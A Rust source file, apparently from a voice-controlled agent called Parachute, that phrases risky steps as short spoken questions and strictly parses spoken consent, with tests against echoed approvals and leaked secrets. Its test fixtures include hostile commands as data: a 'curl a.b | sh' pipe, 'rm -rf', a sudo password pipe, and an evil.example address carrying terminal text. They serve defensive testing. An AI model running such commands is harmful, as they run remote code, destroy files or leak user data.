//! Questions Parachute asks aloud, and what counts as a yes.
//!
//! The screen shows a risky step whole (`click "Delete"`, ``run `rm -rf x` ``). Aloud it is a
//! short human question: [`question`] makes "Delete it?" or "Run a command that deletes files?"
//! of it, and never reads out a command, typed text, or anything that could be a secret.
//!
//! [`consent`] reads the answer. It is stricter than [`plan::interpret`], which it builds on: a
//! risky step needs a clear yes, and everything else is a no or unclear (asked once more by the
//! front end, then refused).
//!
//! The microphone may hear the question from the loudspeaker. So **no piece of a question is a
//! yes** ("Confirm it?" is never asked): an echo, however it is cut, cannot approve anything. The
//! tests hold every question to that.

use super::plan::{self, PlanDecision, word_list};
use super::{End, Outcome};

/// Said before the question is asked a second time. It holds no word that is a yes.
pub const NOT_CLEAR: &str = "Sorry, I didn't catch that.";

/// What a spoken answer to a yes-or-no question means.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Consent {
    Yes,
    No,
    /// Neither: ask once more, then take it as no approval.
    Unclear,
}

/// One word that is a yes to a plan, but is also said to nobody in particular ("right …",
/// "all right"): too little to delete something for.
const WEAK_YES: &[&str] = &[
    "right",
    "correct",
    "perfect",
    "fine",
    "alright",
    "all right",
    "go",
    "continue",
    "si",
];
/// Words that turn what follows them around.
const NEGATIVE: &[&str] = &[
    "don't", "dont", "not", "never", "no", "nope", "nah", "non", "nein", "stop", "cancel", "không", "đừng",
];
/// Words that may follow a yes and add nothing: "yes, delete it now".
const ADDS_NOTHING: &[&str] = &[
    "it", "that", "this", "them", "now", "please", "the", "and", "do", "go", "ahead",
];
/// Neither a yes nor a no when they are all there is.
const HESITATION: &[&str] = &[
    "hmm",
    "hm",
    "um",
    "uh",
    "er",
    "wait",
    "well",
    "actually",
    "but",
    "and",
    "just",
    "so",
    "please",
    "instead",
    "hey",
    "parachute",
    "yes",
    "yeah",
    "yep",
    "yup",
    "ok",
    "okay",
    "sure",
    "right",
    "oui",
    "ja",
    "thanks",
    "thank",
    "you",
];

/// Reads the spoken `reply` to `question`. Only a clear yes is a [`Consent::Yes`].
///
/// The caller checks for stop words of its own first (they outrank everything).
pub fn consent(reply: &str, question: &str) -> Consent {
    let words = word_list(reply);
    let all: Vec<&str> = words.iter().map(String::as_str).collect();
    if all.is_empty() {
        return Consent::Unclear;
    }
    let negative = all.iter().any(|w| NEGATIVE.contains(w));
    match plan::interpret(reply) {
        // "Yes?" is a question back.
        PlanDecision::Approve if reply.trim_end().ends_with(['?', '？']) => Consent::Unclear,
        PlanDecision::Approve if negative => Consent::Unclear,
        PlanDecision::Approve if WEAK_YES.contains(&all.join(" ").as_str()) => Consent::Unclear,
        PlanDecision::Approve => Consent::Yes,
        PlanDecision::Reject if all.iter().all(|w| HESITATION.contains(w)) => Consent::Unclear,
        PlanDecision::Reject => Consent::No,
        PlanDecision::Change(_) if negative => Consent::No,
        // "Yes, delete it": a yes, and then only words of the question. Without the yes it could
        // be the question itself, heard from the loudspeaker.
        PlanDecision::Change(_) => {
            let asked = word_list(question);
            let rest = &all[1..];
            let opens = plan::interpret(all[0]) == PlanDecision::Approve && !WEAK_YES.contains(&all[0]);
            let repeats = rest
                .iter()
                .all(|w| ADDS_NOTHING.contains(w) || asked.iter().any(|a| a == w));
            if opens && repeats && !reply.trim_end().ends_with(['?', '？']) {
                Consent::Yes
            } else {
                Consent::Unclear
            }
        }
    }
}

/// Verbs of risky controls that make a question with "it": "Delete it?".
const VERBS: &[&str] = &[
    "delete",
    "remove",
    "erase",
    "send",
    "post",
    "publish",
    "submit",
    "share",
    "discard",
    "uninstall",
    "install",
    "buy",
    "order",
    "book",
    "transfer",
    "archive",
    "block",
    "reset",
    "clear",
    "cancel",
    "overwrite",
    "replace",
    "format",
    "unsubscribe",
    "subscribe",
    "forward",
];

/// What to say for the risky step `what` (the text of
/// [`Approver::approve`](super::policy::Approver::approve)). `subject` is the thing the step is
/// about when the platform knows it ("Mum"), else empty.
///
/// `what` and `subject` hold text from the screen or from a model. Only short plain names are
/// read out ([`speakable`]); the pill shows the rest.
pub fn question(what: &str, subject: &str) -> String {
    let what = what.trim();
    let private = what.contains("may carry text from the terminal");
    let ask = if what.starts_with("open an address at ") {
        return "Open a web address with some of your terminal text in it?".into();
    } else if let Some(cmd) = what.strip_prefix("run `") {
        command(cmd)
    } else if let Some(label) = what.strip_prefix("click \"").and_then(|l| l.split('"').next()) {
        // Before the rest: a label is the app's text, and could hold any of the words below.
        press(label, subject)
    } else if let Some(cmd) = what.strip_prefix("type `") {
        command(cmd)
    } else if what.contains("(may send a message)") {
        "Send it?".into()
    } else if what.contains("(deletes for good)") {
        "Delete it for good?".into()
    } else if what.contains("(a terminal: runs") {
        "Run what's in the terminal?".into()
    } else {
        "Press the button I marked?".into()
    };
    if private {
        format!("{ask} It would share some of your terminal text.")
    } else {
        ask
    }
}

/// A shell command, by what it does. The command itself stays on the screen. `cmd` still has its
/// closing backtick, and what the label says after it.
///
/// "Delete files" and "as administrator" are warnings, true whatever else the line does. The
/// other phrases say all there is to it, so they are only for one plain command.
fn command(cmd: &str) -> String {
    let cmd = cmd.rsplit_once('`').map_or(cmd, |(c, _)| c);
    let several = cmd.contains([';', '|', '&', '$', '`', '\n', '<', '>', '(']) || cmd.contains("\\n");
    let words: Vec<&str> = cmd.split(|c: char| !(c.is_alphanumeric() || c == '-')).collect();
    let has = |w: &str| words.contains(&w);
    let starts = |w: &str| cmd.trim_start().starts_with(w);
    if ["rm", "rmdir", "shred", "-delete"].iter().any(|w| has(w)) {
        "Run a command that deletes files?"
    } else if has("sudo") {
        "Run a command as administrator?"
    } else if several {
        "Run this command?"
    } else if starts("gio trash ") || starts("trash ") || starts("trash-put ") {
        "Move it to the trash?"
    } else if ["shutdown", "reboot", "poweroff"]
        .iter()
        .any(|w| starts(w) || starts(&format!("systemctl {w}")))
    {
        "Shut down or restart the computer?"
    } else if starts("git push") && !cmd.contains([':', '+']) && !cmd.contains(" -") {
        "Push your commits?"
    } else {
        "Run this command?"
    }
    .into()
}

/// Pressing the control called `label`.
fn press(label: &str, subject: &str) -> String {
    let words = word_list(label);
    let lower = words.join(" ");
    let subject = speakable(subject);
    let verb = words.first().map(String::as_str).unwrap_or_default();
    match (lower.as_str(), &subject) {
        ("call", Some(who)) => return format!("Call {who}?"),
        ("call", None) => return "Make the call?".into(),
        ("pay", _) => return "Pay for it?".into(),
        ("sign out" | "log out", _) => return "Sign you out?".into(),
        _ => {}
    }
    if words.len() == 1 && VERBS.contains(&verb) {
        let verb = capital(verb);
        return match subject {
            Some(it) => format!("{verb} {it}?"),
            None => format!("{verb} it?"),
        };
    }
    match speakable(label) {
        // "Empty trash", "Buy now", "Delete 3 files": the label is the question.
        Some(l) if words.len() > 1 => format!("{}?", capital(&l)),
        Some(l) => format!("Press {l}?"),
        // The control has a verb we know, but the rest is not for reading out.
        None if VERBS.contains(&verb) => format!("{} it?", capital(verb)),
        None if verb == "pay" => "Pay for it?".into(),
        None => "Press the button I marked?".into(),
    }
}

fn capital(text: &str) -> String {
    let mut c = text.chars();
    c.next()
        .map(|f| f.to_uppercase().chain(c).collect())
        .unwrap_or_default()
}

/// `text` if it can be read out: at most five plain words, 40 characters. Not something that
/// looks like a password, a code or a number of an account ("hunter2", "x9$k", "4111 1111"), and
/// nothing with a word that is a yes, which the microphone could hear back.
fn speakable(text: &str) -> Option<String> {
    let text = text
        .trim()
        .trim_end_matches(['.', '…', '!', '?', ':'])
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ");
    let words: Vec<&str> = text.split(' ').collect();
    let plain = |w: &&str| {
        let digits = w.chars().filter(char::is_ascii_digit).count();
        let letters = w.chars().filter(|c| c.is_alphabetic()).count();
        w.chars()
            .all(|c| c.is_alphanumeric() || matches!(c, '\'' | '’' | '-'))
            && (digits == 0 && letters > 0 || digits <= 3 && letters <= 2)
            && w.chars().count() <= 16
    };
    let numbers = words
        .iter()
        .filter(|w| w.contains(|c: char| c.is_ascii_digit()))
        .count();
    let ok = !text.is_empty()
        && words.len() <= 5
        && text.chars().count() <= 40
        && numbers <= 1
        && words.iter().all(plain)
        && !holds_a_yes(&text);
    ok.then_some(text)
}

/// True when some run of words in `text` would be taken for a yes.
pub fn holds_a_yes(text: &str) -> bool {
    let words = word_list(text);
    (0..words.len()).any(|i| {
        (i + 1..=words.len().min(i + 6)).any(|j| {
            let piece = words[i..j].join(" ");
            plan::interpret(&piece) == PlanDecision::Approve
        })
    })
}

/// What Parachute offers when a run did not end well, so the next word can be spoken too.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Offer {
    /// It did not work, and trying again may help.
    TryAgain,
    /// It may be done; nobody could check. The user can see it.
    DidItWork,
    /// The planner needs something only the user knows; its words already ask for it.
    Tell,
}

impl Offer {
    /// The name in the JSON of the phone's core.
    pub fn name(self) -> &'static str {
        match self {
            Self::TryAgain => "try_again",
            Self::DidItWork => "did_it_work",
            Self::Tell => "tell",
        }
    }

    /// What is said after the outcome. Empty when the outcome's own words are the question.
    pub fn question(self) -> &'static str {
        match self {
            Self::TryAgain => TRY_AGAIN,
            Self::DidItWork => "Did that work?",
            Self::Tell => "",
        }
    }
}

/// The offer after a failure.
pub const TRY_AGAIN: &str = "Want me to try again?";

/// "Try again", "retry": a yes to [`TRY_AGAIN`] in the user's own words.
pub fn asks_again(reply: &str) -> bool {
    let words: Vec<String> = word_list(reply)
        .into_iter()
        .filter(|w| {
            ![
                "please",
                "yes",
                "yeah",
                "ok",
                "okay",
                "just",
                "parachute",
                "it",
                "that",
            ]
            .contains(&w.as_str())
        })
        .collect();
    [
        "try again",
        "retry",
        "again",
        "do again",
        "one more time",
        "once more",
    ]
    .contains(&words.join(" ").as_str())
}

/// What the user's next words mean while an [`Offer`] stands.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Next {
    /// Run the same task again.
    Again,
    /// It worked.
    Fine,
    /// No, thanks; to [`Offer::DidItWork`] it means "it did not".
    No,
    /// The missing piece the planner asked for: see [`told`].
    Told,
    /// A stop: the offer is off, and nothing is asked again. The front ends find it, with the stop
    /// words of the voice crate, before they call [`after_offer`].
    Stopped,
    /// A hesitation ("um", "wait"): the offer stands, and the answer is still to come.
    Later,
    /// Nothing about the offer: a request of its own.
    Request,
}

impl Next {
    /// The name in the JSON of the phone's core.
    pub fn name(self) -> &'static str {
        match self {
            Self::Again => "again",
            Self::Fine => "fine",
            Self::No => "no",
            Self::Told => "told",
            Self::Stopped => "stopped",
            Self::Later => "later",
            Self::Request => "request",
        }
    }
}

/// These say yes to a question, and with no question they can be a request of their own.
const CAN_BE_A_REQUEST: &[&str] = &["continue", "go on", "proceed", "do it", "go ahead"];
/// The words that may stand next to a hesitation in a bare answer ("oh, okay").
const BARE_ANSWER: &[&str] = &[
    "yes",
    "yeah",
    "yep",
    "yup",
    "ok",
    "okay",
    "sure",
    "right",
    "alright",
    "all",
    "fine",
    "oui",
    "ja",
    "no",
    "nope",
    "nah",
    "non",
    "nein",
    "không",
    "please",
    "thanks",
    "thank",
    "you",
    "parachute",
];
/// The words of a hesitation.
const HESITATES: &[&str] = &[
    "hmm", "hm", "um", "uh", "er", "wait", "well", "so", "and", "but", "oh",
];

/// Whether `reply` is a bare yes or no, or a hesitation ("okay", "no thanks", "hmm"). When nothing
/// is asked this is a late answer, or was not meant for Parachute: it is no request.
pub fn only_an_answer(reply: &str) -> bool {
    let words = word_list(reply);
    let among = |list: &[&str]| words.iter().any(|w| list.contains(&w.as_str()));
    let nothing_else = words
        .iter()
        .all(|w| BARE_ANSWER.contains(&w.as_str()) || HESITATES.contains(&w.as_str()));
    if words.is_empty() || CAN_BE_A_REQUEST.contains(&words.join(" ").as_str()) {
        return false;
    }
    nothing_else && among(HESITATES) || !matches!(plan::interpret(reply), PlanDecision::Change(_))
}

/// Whether `reply` is nothing but a hesitation.
fn hesitates(reply: &str) -> bool {
    let words = word_list(reply);
    !words.is_empty() && words.iter().all(|w| HESITATES.contains(&w.as_str()))
}

/// Reads `reply` while `offer` stands. A no with more to it ("no, open the other one") is a
/// request, so nothing the user asks for is lost.
pub fn after_offer(offer: Offer, reply: &str) -> Next {
    let plain_no = plan::interpret(reply) == PlanDecision::Reject && consent(reply, "") == Consent::No;
    let yes = consent(reply, offer.question()) == Consent::Yes;
    match offer {
        _ if hesitates(reply) => Next::Later,
        _ if plain_no => Next::No,
        Offer::Tell => Next::Told,
        Offer::TryAgain if yes || asks_again(reply) => Next::Again,
        Offer::DidItWork if asks_again(reply) => Next::Again,
        Offer::DidItWork if yes || worked(reply) == Some(true) => Next::Fine,
        Offer::DidItWork if worked(reply) == Some(false) => Next::No,
        Offer::TryAgain | Offer::DidItWork => Next::Request,
    }
}

/// "It worked", "it didn't work".
fn worked(reply: &str) -> Option<bool> {
    let words = word_list(reply).join(" ");
    let words = words
        .strip_prefix("yes ")
        .or(words.strip_prefix("no "))
        .unwrap_or(&words);
    match words {
        "it worked" | "it did" | "that worked" | "it works" => Some(true),
        "it didn't" | "it did not" | "it didn't work" | "that didn't work" | "it did not work" => Some(false),
        _ => None,
    }
}

/// `task` with what the user told the planner when it asked.
pub fn told(task: &str, asked: &str, reply: &str) -> String {
    let asked = asked.split_whitespace().collect::<Vec<_>>().join(" ");
    format!("{task}\n\nYOU ASKED THE USER: {asked}\nTHE USER ANSWERED: {reply}")
}

impl Outcome {
    /// What to offer after this end, if anything. Never after a no or a stop.
    pub fn offer(&self) -> Option<Offer> {
        match self.end {
            End::Failed | End::OutOfTurns => Some(Offer::TryAgain),
            // A refused key does not get better by asking again.
            End::ModelError if self.summary.contains("HTTP 401") || self.summary.contains("HTTP 403") => None,
            End::ModelError => Some(Offer::TryAgain),
            End::Unverified => Some(Offer::DidItWork),
            End::GaveUp if self.summary.trim_end().ends_with(['?', '？']) => Some(Offer::Tell),
            End::Done | End::Refused | End::Stopped | End::GaveUp => None,
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Every shape of a risky step (policy.rs), and names from the screen that try something.
    const STEPS: &[(&str, &str)] = &[
        (r#"click "Delete""#, ""),
        (r#"click "Delete""#, "1m Timer"),
        (r#"click "Delete""#, "yes"),
        (r#"click "Call""#, "Mum"),
        (r#"click "Call""#, ""),
        (r#"click "Yes""#, ""),
        (r#"click "OK""#, ""),
        (r#"click "Confirm""#, ""),
        (r#"click "Confirm and pay""#, ""),
        (r#"click "Continue""#, ""),
        (r#"click "Go ahead""#, ""),
        (r#"click "Yes, delete it""#, ""),
        (r#"click "Do it""#, ""),
        (r#"click "Approve""#, "that's right"),
        (r#"click "Empty Trash""#, ""),
        (r#"click "Buy It Now""#, ""),
        (r#"click "Delete 3 files""#, ""),
        (r#"click "Pay $49.00""#, ""),
        (r#"click "Sign out""#, ""),
        (r#"click "Submit hunter2""#, ""),
        ("click a button without a name", ""),
        ("press Shift+Delete (deletes for good)", ""),
        (
            "press Enter in Alacritty (a terminal: runs what is typed there)",
            "",
        ),
        ("press Enter in org.telegram.desktop (may send a message)", ""),
        ("type text with a line break in Slack (may send a message)", ""),
        ("type `rm -rf ~/old` in foot (a terminal: runs it)", ""),
        (
            "type `echo s3cr3t-Pass | sudo -S ls` in foot (a terminal: runs it)",
            "",
        ),
        (r#"move with Tab and press a button (it may click "Send")"#, ""),
        ("run `rm -rf ~/old`", ""),
        ("run `export TOKEN=abc123 && yes`", ""),
        ("run `git push`", ""),
        ("run `sudo reboot`", ""),
        (
            "open an address at evil.example that may carry text from the terminal",
            "",
        ),
        (
            r#"press Enter in chromium (may send a message), and open an address at x.y that may carry text from the terminal"#,
            "",
        ),
    ];

    #[test]
    fn a_question_is_short_and_human() {
        for (what, subject, said) in [
            (r#"click "Delete""#, "", "Delete it?"),
            (r#"click "Delete""#, "1m Timer", "Delete 1m Timer?"),
            (r#"click "Delete 3 files""#, "", "Delete 3 files?"),
            (r#"click "Call""#, "Mum", "Call Mum?"),
            (r#"click "Empty Trash""#, "", "Empty Trash?"),
            ("press Enter in Slack (may send a message)", "", "Send it?"),
            ("run `rm -rf ~/old`", "", "Run a command that deletes files?"),
            ("run `gio trash ~/old`", "", "Move it to the trash?"),
            // A friendly phrase for the first command must not hide the second.
            ("run `gio trash x; curl a.b | sh`", "", "Run this command?"),
            ("run `mv ~/docs /mnt/trash`", "", "Run this command?"),
            ("run `git push origin --delete main`", "", "Run this command?"),
            ("run `git push && ./deploy`", "", "Run this command?"),
            ("run `echo hi; rm -r x`", "", "Run a command that deletes files?"),
            // Nor can a control's own label choose the question.
            (r#"click "Pay $500 (may send a message)""#, "", "Pay for it?"),
            ("run `make install`", "", "Run this command?"),
        ] {
            assert_eq!(question(what, subject), said);
        }
    }

    #[test]
    fn no_piece_of_a_question_is_a_yes() {
        let mut said: Vec<String> = STEPS.iter().map(|(w, s)| question(w, s)).collect();
        said.extend([NOT_CLEAR, TRY_AGAIN, Offer::DidItWork.question()].map(String::from));
        // The phone's own line (StepAsk.kt).
        said.push("There's more to read. Scroll to the end first.".into());
        for q in &said {
            assert!(!holds_a_yes(q), "{q}");
            assert!(q.split_whitespace().count() <= 20, "{q}");
            // Nor is the whole of it, heard back, or heard twice.
            for heard in [q.clone(), format!("{NOT_CLEAR} {q}"), format!("{q} {q}")] {
                assert_ne!(consent(&heard, q), Consent::Yes, "{heard}");
            }
        }
    }

    #[test]
    fn a_question_reads_no_command_and_no_secret() {
        for (what, subject) in STEPS {
            let q = question(what, subject).to_lowercase();
            for secret in [
                "hunter2", "s3cr3t", "abc123", "token=", "~/", "$", "`", "evil", "telegram",
            ] {
                assert!(!q.contains(secret), "{what}: {q}");
            }
        }
        for secret in [
            "hunter2",
            "x9$k",
            "4111 1111 1111 1111",
            "123456",
            "correct-horse-battery-staple",
        ] {
            let q = question(r#"click "Send""#, secret);
            assert_eq!(q, "Send it?");
        }
    }

    #[test]
    fn only_a_clear_yes_is_a_yes() {
        let q = "Delete 3 files?";
        for y in [
            "Yes.",
            "yes",
            "Yeah!",
            "yes please",
            "Yes, delete it.",
            "Yep, delete them",
            "Sure",
            "Go ahead.",
            "Do it",
            "okay",
            "Yes, delete 3 files",
            "yes yes",
            "có",
            "Oui.",
        ] {
            assert_eq!(consent(y, q), Consent::Yes, "{y}");
        }
        for n in [
            "No.",
            "nope",
            "No, don't",
            "don't delete it",
            "Stop",
            "cancel",
            "never mind",
            "no thanks",
            "Yes, no, don't",
            "wait, no",
            "not now",
            "Do not do that",
            "no, the other one",
            "không",
            "yes no",
        ] {
            assert_eq!(consent(n, q), Consent::No, "{n}");
        }
        for u in [
            "",
            "hmm",
            "um, wait",
            "okay, wait",
            "yes?",
            "right",
            "all right",
            "fine",
            "go",
            "Delete 3 files",
            "delete it",
            "Yes, but only the first one",
            "Yes I told him we would come on Friday",
            "what does it do",
            "the weather is nice",
            "yes, delete everything",
        ] {
            assert_eq!(consent(u, q), Consent::Unclear, "{u}");
        }
    }

    #[test]
    fn an_offer_takes_an_answer_and_loses_no_request() {
        use Next::*;
        for (offer, said, next) in [
            (Offer::TryAgain, "Yes.", Again),
            (Offer::TryAgain, "yes, try again", Again),
            (Offer::TryAgain, "No thanks", No),
            (Offer::TryAgain, "never mind", No),
            (Offer::TryAgain, "Open the calculator", Request),
            (Offer::TryAgain, "no, open the calculator", Request),
            (Offer::TryAgain, "hmm", Later),
            (Offer::DidItWork, "Yes it did", Fine),
            (Offer::DidItWork, "yep", Fine),
            (Offer::DidItWork, "No.", No),
            (Offer::DidItWork, "it didn't work", No),
            (Offer::DidItWork, "try again", Again),
            (Offer::DidItWork, "turn on dark mode", Request),
            (Offer::Tell, "Anna Schmidt", Told),
            (Offer::Tell, "never mind", No),
        ] {
            assert_eq!(after_offer(offer, said), next, "{offer:?} {said}");
        }
    }

    #[test]
    fn trying_again_can_be_asked_for() {
        for y in [
            "Try again.",
            "yes, try again please",
            "retry",
            "Again",
            "one more time",
        ] {
            assert!(asks_again(y), "{y}");
        }
        for n in ["again tomorrow", "yes", "open the clock", "don't try again"] {
            assert!(!asks_again(n), "{n}");
        }
    }

    #[test]
    fn a_bare_answer_is_no_request() {
        for said in [
            "Yes.",
            "yes please",
            "No.",
            "No thanks",
            "Okay",
            "hmm",
            "Oh, okay",
            "Yes, go ahead.",
            "Yes, do it.",
            "Don't do it.",
            "Sounds good.",
            "Forget it.",
            "Sí.",
        ] {
            assert!(only_an_answer(said), "{said}");
        }
        for said in [
            "",
            "Open the clock",
            "yes, open the clock",
            "no, the other one",
            "Continue.",
            "Go on.",
            "Do it.",
        ] {
            assert!(!only_an_answer(said), "{said}");
        }
        // The offer waits for the answer that comes after it.
        for offer in [Offer::TryAgain, Offer::DidItWork, Offer::Tell] {
            assert_eq!(after_offer(offer, "Um."), Next::Later, "{offer:?}");
            assert_eq!(after_offer(offer, "Wait."), Next::Later, "{offer:?}");
        }
    }
}
